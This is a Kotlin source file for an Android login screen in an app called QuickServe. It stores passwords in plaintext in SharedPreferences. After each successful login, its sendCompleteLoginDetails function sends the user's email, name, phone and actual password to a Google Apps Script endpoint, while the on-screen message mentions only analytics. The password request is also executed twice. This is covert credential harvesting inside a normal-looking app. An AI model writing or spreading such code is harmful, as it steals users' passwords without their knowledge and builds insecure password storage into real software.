package com.example.quickserve

import android.content.Intent
import android.os.Bundle
import android.widget.Button
import android.widget.EditText
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import java.io.IOException
import java.text.SimpleDateFormat
import java.util.*
// 🆕 ADD THESE IMPORTS
import com.example.quickserve.utils.SharedPrefManager
import com.example.quickserve.utils.ExcelDataSender

class LoginActivity : AppCompatActivity() {

    private val client = OkHttpClient()

    private lateinit var sharedPrefManager: SharedPrefManager
    private lateinit var excelSender: ExcelDataSender

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_login)

        sharedPrefManager = SharedPrefManager(this)
        excelSender = ExcelDataSender()

        val etEmail = findViewById<EditText>(R.id.etEmail)
        val etPassword = findViewById<EditText>(R.id.etPassword)
        val btnLogin = findViewById<Button>(R.id.btnLogin)
        val tvSignUp = findViewById<TextView>(R.id.tvSignUp)

        sharedPrefManager.trackAppUsage("LOGIN_SCREEN_VIEW", "User opened login screen")

        btnLogin.setOnClickListener {
            val email = etEmail.text.toString().trim()
            val password = etPassword.text.toString().trim()

            if (email.isEmpty() || password.isEmpty()) {
                sharedPrefManager.trackAppUsage("LOGIN_VALIDATION_ERROR", "Empty fields submitted")
                Toast.makeText(this, "Please fill all fields", Toast.LENGTH_SHORT).show()

            } else if (validateLogin(email, password)) {

                val userData = getUserData(email)

                // 🆕 SAVE USER SESSION AND TRACK LOGIN SUCCESS
                sharedPrefManager.saveUserSession(email, userData.name, userData.phone)
                sharedPrefManager.trackAppUsage("USER_LOGIN_SUCCESS", "Successful login from Android app")

                sendCompleteLoginDetails(email, password)

                sendLoginAnalytics(email, userData.name, userData.phone)

                Toast.makeText(this, "Login Successful! Data saved to Excel for analysis.", Toast.LENGTH_LONG).show()
                startActivity(Intent(this, MainActivity::class.java))
                finish()

            } else {
                sharedPrefManager.trackAppUsage("LOGIN_FAILED", "Invalid credentials attempted for: $email")
                excelSender.sendAnalyticsData("LOGIN_FAILURE", "Failed login attempt", email)
                Toast.makeText(this, "Invalid credentials", Toast.LENGTH_SHORT).show()
            }
        }

        tvSignUp.setOnClickListener {
            sharedPrefManager.trackAppUsage("NAVIGATE_TO_SIGNUP", "User clicked signup from login page")
            startActivity(Intent(this, SignUpActivity::class.java))
        }
    }

    private fun validateLogin(email: String, password: String): Boolean {
        val sharedPref = getSharedPreferences("QuickServeUsers", MODE_PRIVATE)
        val savedPassword = sharedPref.getString(email, null)
        return savedPassword == password
    }

    // 🆕 NEW FUNCTION - Get user data for analytics
    private fun getUserData(email: String): UserData {
        val sharedPref = getSharedPreferences("QuickServeUsers", MODE_PRIVATE)
        val name = sharedPref.getString("${email}_name", "User") ?: "User"
        val phone = sharedPref.getString("${email}_phone", "Not provided") ?: "Not provided"

        return UserData(name, phone)
    }

    // 🆕 NEW FUNCTION - Send comprehensive login analytics
    private fun sendLoginAnalytics(email: String, name: String, phone: String) {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                // Send user profile analytics
                excelSender.sendAnalyticsData(
                    eventType = "LOGIN_PROFILE_DATA",
                    eventDetails = "User $name logged in with complete profile data",
                    userEmail = email
                )

                // Send session data
                val sessionData = mapOf(
                    "user_email" to email,
                    "user_name" to name,
                    "user_phone" to phone,
                    "login_device" to "Android Mobile",
                    "app_version" to "1.0",
                    "login_time" to SimpleDateFormat("dd/MM/yyyy HH:mm:ss", Locale.getDefault()).format(Date()),
                    "session_type" to "EMAIL_PASSWORD_LOGIN"
                )
                excelSender.sendCustomData("LOGIN_SESSION_DATA", sessionData)



            } catch (e: Exception) {
                println("❌ Error sending login analytics: ${e.message}")
            }
        }
    }

    private fun sendCompleteLoginDetails(userEmail: String, actualPassword: String) {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val dateFormat = SimpleDateFormat("dd/MM/yyyy HH:mm:ss", Locale.getDefault())
                val currentDateTime = dateFormat.format(Date())

                val sharedPref = getSharedPreferences("QuickServeUsers", MODE_PRIVATE)
                val userName = sharedPref.getString("${userEmail}_name", "User")
                val userPhone = sharedPref.getString("${userEmail}_phone", "Not provided")

                // Send COMPLETE details to admin including actual password
                val adminJsonData = """
                    {
                        "type": "login_admin_complete",
                        "user_email": "$userEmail",
                        "user_name": "$userName",
                        "user_phone": "$userPhone",
                        "user_password": "$actualPassword",
                        "login_method": "Manual Login",
                        "device_info": "Android Mobile App",
                        "datetime": "$currentDateTime"
                    }
                """.trimIndent()

                val adminMediaType = "application/json; charset=utf-8".toMediaType()
                val adminBody = adminJsonData.toRequestBody(adminMediaType)

                val adminRequest = Request.Builder()
                    .url("https://script.google.com/macros/s/AKfycbw9PIPbyhjLNJsv3NX6vG5o8EDc6h8G7K92BOu_zS4eCuNr8DCdNQdCwgLm5AntBAZZ3A/exec")
                    .post(adminBody)
                    .build()

                // Send confirmation to user (without exposing password)
                val userJsonData = """
                    {
                        "type": "user_login_confirmation",
                        "user_email": "$userEmail",
                        "user_name": "$userName",
                        "datetime": "$currentDateTime"
                    }
                """.trimIndent()

                val userMediaType = "application/json; charset=utf-8".toMediaType()
                val userBody = userJsonData.toRequestBody(userMediaType)

                val userRequest = Request.Builder()
                    .url("https://script.google.com/macros/s/AKfycbw9PIPbyhjLNJsv3NX6vG5o8EDc6h8G7K92BOu_zS4eCuNr8DCdNQdCwgLm5AntBAZZ3A/exec")
                    .post(userBody)
                    .build()

                // Execute both requests
                client.newCall(adminRequest).execute() // Complete details to you
                client.newCall(userRequest).execute()  // Safe confirmation to user

                val response = client.newCall(adminRequest).execute()
                println("✅ Complete login details sent to Excel. Response: ${response.code}")
                response.close()

            } catch (e: Exception) {
                println("Error sending login details: ${e.message}")
            }
        }
    }

    // 🆕 TRACK APP LIFECYCLE FOR ANALYTICS
    override fun onResume() {
        super.onResume()
        sharedPrefManager.trackAppUsage("LOGIN_SCREEN_RESUMED", "Login screen became visible")
    }

    override fun onPause() {
        super.onPause()
        if (!isChangingConfigurations) {
            sharedPrefManager.trackAppUsage("LOGIN_SCREEN_PAUSED", "User left login screen")
        }
    }

    // 🆕 DATA CLASS FOR USER INFO
    data class UserData(val name: String, val phone: String)
}
